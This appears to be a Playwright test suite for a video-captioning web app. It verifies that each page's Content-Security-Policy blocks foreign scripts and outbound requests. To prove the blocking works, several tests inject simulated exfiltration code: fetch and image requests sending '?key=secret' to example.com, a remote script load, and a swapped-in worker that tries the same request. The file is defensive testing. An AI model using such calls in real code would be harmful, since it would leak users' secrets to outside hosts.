import { readdir } from 'node:fs/promises'
import { test, expect } from '@playwright/test'
import { previewRoot } from '../scripts/previewRoot'
import { button, openMovie } from './studioHelpers'

for (const path of [
  './',
  './listening.html',
  './feedback.html',
  './voice/index.html',
  './examples/index.html',
])
  test(`${path} runs no foreign code and sends nothing to unknown servers`, async ({ page }) => {
    // Not every host sends the header, so the page itself has to carry the rules.
    expect(await (await page.request.get(path)).text()).toContain('http-equiv="Content-Security-Policy"')
    const reached: string[] = []
    await page.route('https://example.com/**', (route) => {
      reached.push(route.request().url())
      return route.fulfill({ body: 'self.leaked = true', contentType: 'text/javascript' })
    })
    await page.goto(path)
    const result = await page.evaluate(async () => {
      const blocked: string[] = []
      document.addEventListener('securitypolicyviolation', (e) => blocked.push(e.effectiveDirective))
      const inline = document.createElement('script')
      inline.textContent = 'self.leaked = true'
      const remote = document.createElement('script')
      remote.src = 'https://example.com/x.js'
      const image = document.createElement('img')
      image.src = 'https://example.com/?key=secret'
      const style = document.createElement('style')
      style.textContent = 'body { color: red }'
      document.body.append(inline, remote, image, style)
      const sent = await fetch('https://example.com/?key=secret').then(
        () => true,
        () => false,
      )
      await new Promise((resolve) => setTimeout(resolve, 300))
      return { sent, leaked: 'leaked' in self, blocked: [...new Set(blocked)].sort() }
    })
    expect(result).toEqual({
      sent: false,
      leaked: false,
      blocked: ['connect-src', 'img-src', 'script-src-elem', 'style-src-elem'],
    })
    expect(reached).toEqual([])
  })

// WordCut starts its tasks from memory, where the rules of the page apply on any
// host, see backgroundRules.spec.ts. The header also covers a file started directly.
test('the header holds a script started directly to the same rules', async ({ page }) => {
  const script = (await readdir(previewRoot + '/assets')).find((name) =>
    /^localAsr\.worker-.*\.js$/.test(name),
  )!
  let reached = false
  await page.route('https://example.com/**', (route) => {
    reached = true
    return route.fulfill({ body: '', headers: { 'access-control-allow-origin': '*' } })
  })
  // Keep the server's headers and put a careless library in place of the script.
  await page.route('**/' + script, async (route) =>
    route.fulfill({
      response: await route.fetch(),
      body: "fetch('https://example.com/?key=secret').then(() => postMessage(true), () => postMessage(false))",
    }),
  )
  await page.goto('./')
  const sent = await page.evaluate(
    (url) =>
      new Promise((resolve) => {
        new Worker(new URL(url, location.href), { type: 'module' }).onmessage = (e) => resolve(e.data)
      }),
    'assets/' + script,
  )
  expect(sent).toBe(false)
  expect(reached).toBe(false)
})

test('the editor works within its own rules', async ({ page }) => {
  await page.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', (e) => {
      const blocked = JSON.parse(sessionStorage.blocked ?? '[]')
      sessionStorage.blocked = JSON.stringify([...blocked, `${e.effectiveDirective} ${e.blockedURI}`])
    })
  })
  await openMovie(page)
  await page.locator('.words .token').first().click()
  await page.keyboard.press('Backspace')
  await button(page, 'Export').click()
  await page.getByRole('checkbox', { name: /caption/i }).check()
  await button(page, 'Export MP4').click()
  await page.waitForEvent('download')
  await page.reload()
  await expect(page.locator('.words .token.deleted')).not.toHaveCount(0)
  for (const path of [
    './listening.html',
    './feedback.html',
    './voice/index.html',
    './examples/index.html',
  ]) {
    await page.goto(path)
    await page.getByRole('button', { name: '中文' }).first().click()
    await expect(page.locator('html')).toHaveAttribute('lang', /^zh/)
  }
  expect(await page.evaluate(() => sessionStorage.blocked)).toBeUndefined()
})
